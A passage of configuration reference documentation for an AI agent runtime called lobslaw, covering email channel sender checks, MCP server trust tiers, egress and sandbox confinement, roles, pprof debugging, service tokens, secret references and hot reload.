# its ACI. Only direct messages are answered; group messages are ignored.
# Each message is its own turn: [gateway] queue_mode "debounce" and
# "smart" apply as "serial" here, since a folded message would be marked
# read before the turn it joined was taken.
[gateway.channels.user_scopes]
"6d3c1a2b-0f4e-4c5d-9a8b-7c6d5e4f3a2b" = "owner"

[[gateway.channels]]
# A mailbox the operator provides, read over IMAP and answered over SMTP,
# through the egress proxy as role gateway/email, which may reach only
# these two hosts. At most one channel may have type = "email", and it
# polls on one node of a cluster at a time. Ports 993 and 465 are
# implicit TLS; any other port must offer STARTTLS, and credentials are
# never sent without TLS.
type         = "email"
address      = "assistant@example.com"     # replies come from here
imap_addr    = "imap.fastmail.com:993"
smtp_addr    = "smtp.fastmail.com:465"
username     = "assistant@example.com"     # empty → address
password_ref = "env:LOBSLAW_MAIL_PASSWORD"  # an app password
mailbox      = "INBOX"                      # empty → INBOX
poll_interval = "1m"                        # zero → 1m
# The receiving server whose Authentication-Results header is believed.
# Only the topmost such header counts; one from any other server, or
# lower down, came with the message and is ignored. That server must
# remove Authentication-Results headers that arrive claiming its own
# name, as the large providers do; otherwise a sender could forge one.
# "*.messagingengine.com" matches that domain's hosts, not the domain.
trusted_authserv_ids = ["*.messagingengine.com"]
# A domain pass proves the domain sent the mail, not which of its
# accounts did. A sender is believed when that server records it logged
# in as exactly that address (smtp.auth), or when its domain is listed
# here and passes DMARC, or SPF or DKIM aligned with it. List only
# domains whose mail service lets each account send solely as its own
# address, such as a personal mail provider. Empty → smtp.auth only.
trusted_sender_domains = ["fastmail.com"]

# Who may email the bot, by address. Anyone else, mail that fails the
# check above, auto-replies, bounces, list mail and the bot's own mail
# get no reply and stay unread. [gateway] unknown_user_scope does not
# apply. Each email thread from a sender is one conversation; email turns
# count as having read untrusted content, as a fetched page does, and
# quoted earlier messages are not part of the turn. A message is marked
# read only once its turn is taken. A reply the SMTP server certainly did
# not take is kept and sent again on later polls, with the same
# Message-ID, for up to an hour at the default interval; one whose fate
# is unknown is never sent again.
[gateway.channels.user_scopes]
"owner@example.com" = "owner"
```

## `[mcp]`

```toml
[mcp]
allow_remote = false   # the default
```

| Key | Default | Meaning |
|---|---|---|
| `allow_remote` | `false` | Allows `url` servers. A `url` server with this unset stops the node at start, naming this key |

Remote servers are off unless you turn them on. A remote server
receives every argument of every call routed to it, and writes the tool
descriptions the model reads, so having pasted an example is not enough
to reach one. An environment override (`LOBSLAW__MCP__SERVERS__<NAME>__URL`)
and a `url` entry in a `.mcp.json` beside `config.toml` meet the same check.

> **Upgrading: three MCP configs that used to work no longer do.**
>
> - **A `url` server without `allow_remote`** stops the node at start. Before
>   this release a `url` was enough to go remote. Add
>   `[mcp] allow_remote = true` if you meant it.
> - **An `http://` url**, including a server on your LAN or `localhost`, stops
>   the node at start. Serve it over HTTPS (a reverse proxy with an internal
>   CA is enough), then change the url to `https://`. There is no plaintext
>   opt-out.
> - **Any MCP server, stdio included, under a SOUL.md `min_trust_tier` of
>   `private` or `local`.** Servers now default to `trust_tier = "public"` and
>   are checked on every call, so the node starts but every call to an
>   undeclared server fails with a trust-floor error. Declare `trust_tier` on
>   each server you trust with that data.
>
> The start-up errors name the server and the setting. A config that also
> sets `url` and `command` on one server now fails at start too, where
> before the server was skipped with a warning.

## `[mcp.servers.<name>]`

Two shapes, and a server is one or the other. `command` spawns a
subprocess and talks to it over stdio; `url` reaches a server someone
else is running, over MCP's HTTP+SSE binding. Declaring both is
refused at start.

**Remote (SSE):**

```toml
[mcp]
allow_remote = true

[mcp.servers.kitchenowl]
url          = "https://kitchen.example.net/mcp/sse"
bearer_token = "env:KITCHENOWL_TOKEN"
trust_tier   = "private"
```

**Local (stdio):**

```toml
[mcp.servers.minimax]
command  = "uvx"
args     = ["minimax-mcp-server"]
env      = { MINIMAX_API_KEY = "ref:env:MINIMAX_API_KEY" }
networks = ["api.minimax.chat"]
```

| Field | Shape | Meaning |
|---|---|---|
| `url` | remote | SSE endpoint, `https://` only. Its host **is** the egress allowlist |
| `bearer_token` | remote | Secret ref → `Authorization: Bearer <value>`. The usual case |
| `headers` / `secret_headers` | remote | Everything else, verbatim. Sent on the stream *and* every POST |
| `command` / `args` | stdio | The subprocess to spawn |
| `env` / `secret_env` | stdio | Its environment |
| `networks` | stdio | Hosts the subprocess may reach. **Empty means none** |
| `network_isolation` | stdio | `true` runs the server in its own network namespace, so `networks` is enforced rather than advisory. Linux only; needs `security.egress_uds_path`, and the server must honour `HTTPS_PROXY` |
| `install` | stdio | Runs before each start, under the server's own sandbox policy and private cache (without `network_isolation`, so it can reach the package registry, unless `[sandbox] require` lists `netns`: then it stays isolated and the registry must be in `networks`); pin the version, because this is the supply-chain boundary |
| `disabled` | both | Declared but not started |
| `catalog` | both | `"dispatcher"` advertises this server as one tool named after the server. Default `"flat"` advertises each tool separately |
| `trust_tier` | both | `public` (default), `private` or `local`. Checked against `min_trust_tier` in SOUL.md before a call's arguments are sent, the same floor providers meet |
| `trust_output` | both | `true` declares that the server returns your own data, such as device state, rather than text other people wrote. Its output then doesn't count as untrusted content, so calling it doesn't make later outbound or irreversible actions need approval. Default `false`; only this config can set it, never a plugin manifest or `mcp_add` |
| `read_only_tools` | both | Tool names, as the server lists them, that only read your own data and change nothing. After a turn has read untrusted content they still run without approval; the server's other tools stay gated. Their risk tier is unchanged, so delegation limits and flagged-work approval apply as before. Their arguments are still sent to the server, so list only tools that change nothing. A blank or repeated name is a config error; a name the server doesn't offer is logged. Default empty; only this config can set it, never a plugin manifest or `mcp_add` |
| `tool_risk` | both | Raises named tools, as the server lists them, above their default tier of `communicating`: tool name = `"communicating"` or `"irreversible"`. A tool's effective tier is the **highest** of that default, the server's own `destructiveHint` annotation and this setting, so a server's hints only ever raise a tier, and `readOnlyHint` is ignored. A delegation ceiling allowing `communicating` no longer allows a tool raised to `irreversible`, including by a hint the server adds after reconnecting. A tier that changes when the server reconnects is logged as a warning naming the tool and both tiers. A blank name, a tier below `communicating`, or a tool also in `read_only_tools` marked `irreversible` is a config error; a name the server doesn't offer is logged. Default empty; only this config can set it, never a plugin manifest or `mcp_add`. `lobslaw doctor` lists irreversible tools that config rules refuse or that will ask on every call |

With `catalog = "dispatcher"`, the model runs `inventory.find` by calling
`inventory` with `{"op":"find","args":{"reference":"item-23"}}`. The
dispatcher description lists the available operations and marks
optional arguments with `?`. Call `help` with `args = {}` for the operation
list, or with `args = {"topic":"find"}` for the full description and schema.
If a server has an operation called `help`, use `~help` to run it. Operation
names that already start with `~` get one extra `~`.

The same call format applies to the builtin dispatcher. Lobslaw checks
required arguments and JSON types, including map values typed by
`additionalProperties`, refuses keys an operation closes with
`additionalProperties: false`, and returns the operation's schema if
validation fails. In an object with `patternProperties`, only declared
keys are checked, because JSON Schema patterns are ECMA-262 regular
expressions and are not matched here. `$ref`, `oneOf` and `pattern` are
not checked either. Arguments under constraints Lobslaw does not check
are sent to the tool without local validation of those constraints.
Whether the tool validates them depends on its implementation; Lobslaw
does not enforce it.

Bot tool lists and policy rules still use the original
tool names, such as `inventory.find` and `read_file`. Each bot sees only
its admitted operations. If a dispatcher name is already in use by a tool,
the affected group stays flat. An MCP dispatcher named `tools` takes
precedence over builtin folding.

**A remote url is `https://` or nothing.** `http://` is refused,
`localhost` and `127.0.0.1` included: a plaintext exemption for local
development is the line that ends up in a deployed config. Credentials go
in `bearer_token` or `secret_headers`; a url carrying `user:pass@` is
refused. The server may not move the session to `http://` either, through
a redirect or through the endpoint it names.

**Set `trust_tier` if you set a floor.** Without one a server is
`public`, so a SOUL.md `min_trust_tier = "private"` refuses its calls
until the entry says otherwise. That covers stdio servers too: a
subprocess may send what it is given anywhere it can reach.

Remote tool descriptions, and the descriptions and titles inside their
parameter schemas, reach the model marked as untrusted content, like tool
output and recalled memory, not as instructions. Only prose is wrapped:
`enum`, `const`, `default` and `examples` values stay exactly as sent,
because the model sends them back. A tool whose schema is nested too
deeply to check is withheld entirely rather than passed through. `mcp_list` shows a
remote server as `scheme://host[:port]` only, and its errors carry no url,
because a hosted server's path or query often holds its key.

### Egress is pinned, both ways

Every server gets egress role `mcp/<name>`, and the two shapes enforce
it differently:

- **Remote** — lobslaw makes the HTTP call itself through that role, so
  the allowlist is enforced in-process and the server cannot opt out.
- **Stdio** — the subprocess is handed `HTTPS_PROXY` pointing at the
  proxy. That is a hint a subprocess may ignore, so without
  `network_isolation` a stdio server's `networks` is advisory: it loads
  with a warning and `mcp_list` shows `network_acl: advisory`. With
  `network_isolation = true` the server has no route out except the
  proxy, and the list binds it.

On Linux every stdio server also runs under NoNewPrivs, Landlock,
seccomp and no capabilities, with the system libraries, CA bundles, DNS
files, `/tmp`, harmless devices, its own command's directory and its
own cache directory under `data_dir` (`mcp-cache/<server>/`), which
the launcher is pointed at and no other server can reach. Anything else it needs goes in
`<config-dir>/policy.d/mcp/<name>.toml`, which adds to that default; it
is read when the server starts. It sees `PATH`, `HOME` and its own
`env`, never the rest of the node's environment. Elsewhere a server
starts unconfined with a warning, and one asking for `network_isolation`
fails to start.

Without `network_isolation` the server can connect to any host directly. It
runs in its own user, PID, IPC and UTS namespaces, so it cannot see or signal the
node's processes. A host that refuses user namespaces gets the node's own
instead, with one warning per server; there the server can signal lobslaw and
every process of its user unless the kernel has Landlock ABI 6 (6.12 or later),
which also keeps it off host abstract unix sockets. Naming `user_namespaces` in
`[sandbox] require` refuses that fallback.
`mcp_list` shows what applied to each stdio server as `confinement` (for
example `no_new_privs landlock:v5/9 caps_dropped seccomp:31`), and a
`network_acl` of `enforced` or `advisory`.

### Tool definitions are pinned

The first time a server starts, the node records a sha256 of each tool's name,
description and input schema. When a server's session is rebuilt, a tool whose
definition differs, or that the server did not list before, is withheld: a call to
it fails with a message naming it. The tool list is built once at startup, so the
model keeps being offered a changed tool's old definition until you approve. A
warning names the server, the tool and the digest, and `mcp_list` shows it under `pending_reapproval`
with its `change` (`changed` or `new`) and `sha256`, but not its text. The
`mcp_approve` tool (`server`, `tool`, `sha256`) registers it and takes the new
definition as the pin; it asks you to confirm, naming the digest and showing
the new description and input schema (and, for a changed tool, the approved
ones), each marked untrusted and cut at 2 KiB with a note when it is longer.
The digest must be the one pending. The pins live in memory, so a restart approves
whatever the server lists afresh. Today only a remote server's session is
rebuilt in place, so this covers remote servers.

### Unpinned launcher packages

A server whose `command` and `args` run a package through `npx`, `npm exec`,
`bunx`, `bun x`, `pnpm dlx`, `uvx` or `uv tool run` with no exact version (a
bare name, `@latest` or a range) logs a warning at load naming the server and
the spec, because the version it resolves may change between starts. The
warning is advisory and never refuses.
Pin it: `npx -y pkg@1.2.3` or `uvx pkg==1.2.3`. For uvx, a `uv tool install`
pin in `install` also quiets it. Git and URL specs are not checked.

A stdio server with no `networks` reaches nothing. That is deliberate:
an omission should show up as a denial rather than as unbounded
access.

**A self-hosted server on your LAN needs one more setting.** Smokescreen
refuses RFC1918 destinations whatever the hostname allowlist says, so
`https://kitchen.local/sse` also needs its range in
`security.egress_allow_ranges`. Without it the failure is a proxy
rejection naming neither the range nor the setting that fixes it.

### Adding a server from a chat

`mcp_add` takes a `url` only when `allow_remote` is on; otherwise the
tool does not mention one. A remote addition:

- must reach a host one of your enabled `url` servers already reaches;
  a chat can pick from what you allowed but cannot widen it,
- asks you to confirm, naming the server and the host and port it will
  dial, and that answer covers that one addition,
- may not reuse a name declared here, even one that failed to start.

Every `mcp_add` is node-local and lasts until restart. A stdio addition
also pauses for confirmation, showing the server name, literal command
and arguments, and environment variable names without their values.
Approval covers one addition with that exact specification, including
environment values; changing it requires fresh approval. Session and
permanent grants cannot replace this confirmation. Ordinary tool policy
still applies.

For both forms of `mcp_add`, a confirmation summary
over 2,978 UTF-8 bytes is refused before prompting, so the complete review
text fits every channel. This also applies when resuming older approvals;
the review text is never shortened to fit.

## `[sandbox]`

```toml
[sandbox]
policy_dirs = ["/etc/lobslaw/policy.d"]
require     = ["landlock", "seccomp", "no_new_privs"]
```

Both keys are optional. The sandbox itself is described by policy.d files.

- `policy_dirs` replaces the default policy.d chain (user-global, then config-dir, then cwd). Later directories win when two define the same tool.
- `require` lists mechanisms every sandboxed subprocess must actually get: `landlock`, `landlock_scopes` (Landlock ABI 6, Linux 6.12), `seccomp`, `no_new_privs`, `netns`, `user_namespaces` and `private_root` (a root holding only the tool's granted paths; skills and stdio MCP servers get one, `shell_command` does not). A tool whose policy doesn't ask for one, or whose kernel can't apply it, is refused with an error naming the mechanism instead of running with less, and the target never starts. A tool with no policy at all is refused too. The node won't start on a host that lacks a listed mechanism. An unknown name fails config load. Environment form: `LOBSLAW__SANDBOX__REQUIRE=landlock,seccomp`.

Without `require`, a host that lacks a mechanism logs a warning at boot, and a tool that ran with less than its policy asked for logs one warning per tool and mechanism. `lobslaw trace <turn>` shows what applied to each call. On a kernel with Landlock ABI 6 (6.12 or later) sandboxed tools can also signal only their own processes and connect only to their own abstract unix sockets, so `shell_command` cannot signal a process an earlier call started and a tool cannot reach X11's or some D-Bus setups' abstract sockets.

MCP servers also read `<config-dir>/policy.d/mcp/<name>.toml`; see [`[mcp.servers.<name>]`](#mcpserversname).

## `[skills]`

```toml
[skills]
signing_policy = "prefer"
```

## `[soul]`

```toml
[soul]
path = "SOUL.md"
```

## `[audit.local]`

```toml
[audit.local]
path = "audit/audit-{date}.jsonl"
mode = 0640
```

## `[[user]]`

One entry per human the deployment knows about. Seeded into the
user-preferences bucket on first boot; runtime edits win on subsequent
boots, so this is the initial declaration rather than a live mirror.

```toml
[[user]]
id           = "alice"
display_name = "Alice"
timezone     = "Europe/London"
language     = "en"
roles        = ["operator"]

[[user.channels]]
type    = "telegram"
address = "123456789"

[[user.channels]]
type    = "rest"
address = "alice@idp"
```

`id` is the canonical principal id — the same value `[identity.aliases]`
maps channel ids onto. Everything else is keyed off it. `anon` is reserved
for unauthenticated REST requests and is rejected here and as an alias target.

### `roles`

Policy subjects this person holds, matched by rules written as
`subject = "role:operator"`. A JWT's `roles` claim does the same job for
REST callers; this key is how a channel with no token — Telegram — says
the same thing.

Roles are looked up by resolved principal, so `roles` on `id = "alice"`
covers every channel id `[identity.aliases]` maps to `alice`. A channel
id with no alias entry resolves to itself and therefore matches no
`[[user]]` block, which means an operator arriving on a second channel
needs an alias entry before their role follows them there.

**Holding a role grants nothing on its own.** It only makes the
principal matchable by a rule. Cross-owner memory access in particular
is a policy decision, not a property of the role:

```toml
[[policy.rules]]
id       = "operators-read-any-memory"
subject  = "role:operator"
action   = "memory:read:any"
resource = "memory:*"
effect   = "allow"
priority = 50
```

Nothing seeds that rule. Without it, a `role:operator` principal reads
exactly what they own, the same as anyone else. With it, every widened
read — `memory_search`, passive recall, a cross-owner `memory_forget` —
appends an entry to the audit chain naming the principal and the rule
that allowed it.

`effect = "deny"` and `effect = "require_confirmation"` both refuse the
widening. Confirmation is not offered: two of the three call sites run
with no user in front of them to ask, and an effect chosen to slow
something down must not become the one that speeds it up.

## `[debug]`

Diagnostics that stay off unless asked for.

```toml
[debug]
# Start a pprof server. Unset (the default) starts nothing.
pprof_addr = "127.0.0.1:6060"

# Contention profiling, off by default. Both cost time on every blocking
# operation, so turn them on while investigating and off afterwards.
block_profile_rate    = 10000  # ns of blocked time per sample; 1 records everything
mutex_profile_fraction = 100   # report 1/n contention events; 1 records everything
```

`block` and `mutex` are the profiles worth opening a profiler for on a node
running raft, a gateway and a dozen background loops — and they are the two the
runtime keeps switched off. Left off, `/debug/pprof/block` returns a well-formed
**empty** profile rather than an error, which reads as "no contention" instead
of "not recording". A goroutine dump shows what is blocked; these show what is
blocking it.

pprof has **no authentication**, and its dumps are not innocuous: a heap or
goroutine profile of this process can contain decrypted memory, tokens in
flight, and prompt text. Treat the address as granting read access to
everything the node knows.

Bind loopback wherever loopback is reachable. A container is the case where it
is not — the host cannot reach the container's loopback — so profiling one
means `0.0.0.0:6060` with the port published only to the host. That is allowed
and logged as a warning every time it starts.

`LOBSLAW_PPROF_ADDR` overrides the setting, for attaching to a node that is
already misbehaving without editing its config and restarting it. It only
changes the address of a profiler `pprof_addr` has enabled: set on its own, a
forgotten variable cannot open an unauthenticated memory dump. The override is
logged when it applies. The general config overlay is different:
`LOBSLAW__DEBUG__PPROF_ADDR` *is* `pprof_addr`, set from the environment, so it
does enable pprof. That is how `deploy/podman/lobslaw-local` turns it on for
`LOBSLAW_PPROF_PORT`.

```console
$ curl -s http://127.0.0.1:6060/debug/pprof/goroutine?debug=2   # dump goroutines
$ go tool pprof http://127.0.0.1:6060/debug/pprof/heap          # heap profile
$ curl -s http://127.0.0.1:6060/debug/pprof/goroutineleak?debug=1  # leaked goroutines
```

The last one is Go 1.27's leak profile: goroutines blocked on a primitive that
can no longer be unblocked, found by the garbage collector's reachability
analysis. Nothing registers it here — `pprof.Index` looks profiles up when the
request arrives, so profiles a newer Go adds appear on their own.

### `[debug.profile_capture]`

Periodic CPU profiles written to disk, for building `cmd/lobslaw/default.pgo`
from real use. Off unless `dir` is set; the other values shown are the defaults.

```toml
[debug.profile_capture]
dir      = "/var/lobslaw/data/profiles"  # absolute; created 0700, files written 0600
every    = "10m"  # shortest gap between captures; up to half as much again is added at random
duration = "30s"  # length of every capture; must be shorter than every
keep     = 288    # this node's newest captures kept on disk
```

A window with under one CPU-second of samples is idle and is dropped. While a
capture runs, `/debug/pprof/profile` returns an error, because Go allows one
CPU profile at a time. Collecting and merging the files is covered in
`deploy/docker/README.md` under "Profiles for PGO builds".

Environment overrides use `__` between sections and keys. For hyphenated
sections, use underscores in shell variable names: `LOBSLAW__COMPUTE_TEAMS__ENABLED=true`
and `LOBSLAW__UI_WEB__ENABLED=true`. `LOBSLAW__UI_WEB__PUBLIC_URL` sets `ui-web.public_url`.
Existing underscore sections and keys keep their spelling, such as
`LOBSLAW__SELF_LEARNING__MODE`. Literal hyphenated section names remain accepted
when supplied by an environment manager; supplying both spellings for the same
key is an error. Enabling the console through the environment requires the same
authentication configuration as TOML.

## `[compute-teams]`

Off by default. Enable explicitly with `--compute-teams` or this section;
`--all` enables it.

```toml
[compute-teams]
enabled = true
ask_timeout = "90s"
work_timeout = "5m"
```

| Key | Default | Purpose |
|-----|---------|---------|
| `enabled` | `false` | Enable team coordinators, specialist delegation and durable bot inbox processing. Implies local `compute`. |
| `ask_timeout` | `90s` | Maximum time for one synchronous `ask_bot` child turn. |
| `work_timeout` | `5m` | Maximum time for one queued inbox item or one execution leg of a team task. Time spent waiting for approval is separate. |

Both timeouts accept durations from `1s` through `1h`. Omitted keys and `"0s"`
use the defaults. Set the same values on workers and all Raft members so the
timeouts take effect whichever node leads. A task can end sooner if the caller
deadline, model timeout, or saved task authority expires first. For a slow
model, check any configured `[compute].model_timeout` and
`[compute.roles.main].timeout` as well.

Queued work keeps its claim for at least ten minutes or twice `work_timeout`,
whichever is longer. After a worker crashes before linking the claim to a task,
another worker can take the item once that lease expires.

Ordinary `compute` runs the single assistant without team tools, team seeding or
inbox draining. Teams remain disabled during restore mode. Team ownership is
explicit: an unowned team is inaccessible, and channel routing uses an explicit
binding or the caller's own coordinator.

This gate is independent of `[ui-web]`: enabling teams does not enable the browser
console. For a web-only node, enable teams on its configured compute backend;
the backend's gate controls availability of the remote team console.

## `[auth]`

JWT validation for REST and the web console. There is one validator per node.

```toml
[auth]
require_auth = true
issuer       = "https://<team>.cloudflareaccess.com"
jwks_url     = "https://<team>.cloudflareaccess.com/cdn-cgi/access/certs"
# Or a shared HS256 secret of at least 32 bytes instead of jwks_url:
# allow_hs256    = true
# jwt_secret_ref = "env:LOBSLAW_JWT_SECRET"
```

`require_auth = true` rejects REST requests without a valid token. Left false (the default), a valid token is still honoured; anonymous text requests require a non-empty effective REST scope (`anonymous_rest_scope`, falling back to `unknown_user_scope`) and a loopback peer unless `allow_remote_anonymous = true`. An empty or blank scope requires authentication even on loopback, regardless of `allow_remote_anonymous`. `[ui-web] enabled = true` refuses to load unless `require_auth = true`. See [JWT validation](channels.md#jwt-validation).

## `[ui-web]`

Off by default. `--all` enables it. Enabling it does not imply local compute.

```toml
[ui-web]
enabled = true
backend  = "compute-1:7443"   # cluster gRPC of a compute node; required when compute is off
```

`backend` is the cluster gRPC `host:port` serving `AgentService` and `ConsoleService`. A ui-web node without FunctionCompute fails at boot if this is empty. The browser's data routes, chat streams and approvals are forwarded to the backend; its `compute-teams` gate controls the remote team console. The web node needs neither local compute nor a local team registry.

## Other sections

`[discovery]`, `[observability]`, `[hooks]` — see `pkg/config/config.go` for the full schema. These are stable but rarely-touched.

## `[[gateway.services]]`

Give each outside system its own inbox credential instead of an owner's JWT:

```toml
[[gateway.services]]
name = "ops-runner"
token_ref = "env:LOBSLAW_OPS_RUNNER_TOKEN"
may_post = ["coordinator"]
kinds = ["fyi", "task"]
```

Names are unique, start with a lowercase letter, contain only lowercase ASCII
letters, digits, `_` or `-`, and are at most 63 bytes. `token_ref` is any secret
ref the node resolves, including `[[secrets.providers]]` vaults, when the gateway
starts and on reload. Use a separately
generated random token of at least 32 bytes for each service. Literal, missing,
empty, short and duplicate tokens are refused. Both lists must be non-empty;
`may_post` contains exact bot IDs and `kinds` accepts `task`, `question`, `answer`,
`result` and `fyi`. Requests must supply an explicitly allowed kind.

Send `Authorization: Bearer <service token>` to
`POST /v1/bots/{bot}/inbox` with the usual `kind`, `subject`, `body` and optional
`priority` JSON fields. Only listed bots and kinds are permitted. Every other
route, method and websocket upgrade is refused with 403, including sign-in,
console reads and connector routes. Configure the service on a gateway hosting
the bot registry and inbox; a console-only forwarding node cannot admit service
work. Data contract 8 must already be active so exposure metadata is retained.
No new data contract or schema is introduced.

The sender and requester remain `service:<name>` in the owner's inbox and task
history. The bot treats the content as untrusted and runs with its own identity,
without the owner's roles, scope or connectors. Task approvals still belong to
the bot's human owner. An inbox grant supplies no GitHub or Calendar access.

Each service may post at most 60 items per minute per gateway process. Excess
posts return 429 with `Retry-After` in seconds. The existing 16 KiB body limit,
200-byte subject truncation and 1 MiB JSON request limit apply. Restarting a
gateway resets its rate windows; an unchanged configuration reload preserves
them. Accepted and refused requests produce structured logs with service, bot,
kind and reason, without credentials or message content.

The config-file watcher applies service changes without restarting the listener.
Removing a service or rotating its resolved token revokes the old credential on
that gateway as soon as reload completes; grant edits replace the old grants.
Reload does not cancel work already admitted. Invalid configuration retains the
last valid configuration. Apply changes on every gateway that accepts the token.
After replacing a token file, save or touch `config.toml` to trigger a reload.

## Secret references

Anywhere the schema says `*_ref`:

```
"env:NAME"          # read from environment
"file:/path"        # read from a file (chmod 0600 strongly recommended)
"vault:secret/..."  # planned; not wired yet
"literal:foo"       # inline (testing only — do not use in prod)
```

## Live settings

Four limits can be changed from Hob (Settings, under How hard they work) without editing `config.toml` or restarting. A change reaches turns that start after you save, on every node. A turn already running keeps the value it began with.

| Key | Allowed | Notes |
| --- | --- | --- |
| `compute.limits.max_tool_calls_per_turn` | 1 to 500 | `config.toml` may leave it at 0, which means no cap; Hob shows "Unlimited" |
| `compute.context.tail_tokens` | 1 to 1,000,000 | must stay above `compact_max_summary_tokens` |
| `compute.max_recall` | 1 to 50 | |
| `compute.max_recall_tokens` | 1 to 20,000 | |

Zero is refused here, because in these settings it switches a bound off or restores the default. Set it in `config.toml` if you want that.

A value saved in Hob is stored in the cluster and overrides `config.toml` on every node, so editing the file later has no effect until you choose "Use file value" in Hob. `lobslaw doctor` lists the overrides that differ from the file, but only while the node is stopped; on a running node it reports "not checked". Every other setting stays in `config.toml`; Hob lists them, and shows the TOML line to copy.

Changing a setting needs the `settings:write` policy action on `settings/<key>`. By default the `default-operator-settings-write` rule allows it for the operator role only, and with no matching rule the change is refused. Everyone who is signed in can read the list, but only people who may write see the values of the settings that need a restart. Each change and reset is written to the audit log as `settings.set` or `settings.clear`, with who made it and the value before and after.

## Hot reload

`SIGHUP` reloads `config.toml`:

- Policy rules — applied to next tool call
- Egress ACL — applied to next CONNECT
- mTLS certs — atomic swap, in-flight handshakes unaffected
- Provider list — applied to next LLM call
- Channels — channel-specific; Telegram restart its long-poll, REST closes its listener and re-binds

Anything else (raft listen address, mount paths, encryption key) requires a process restart.
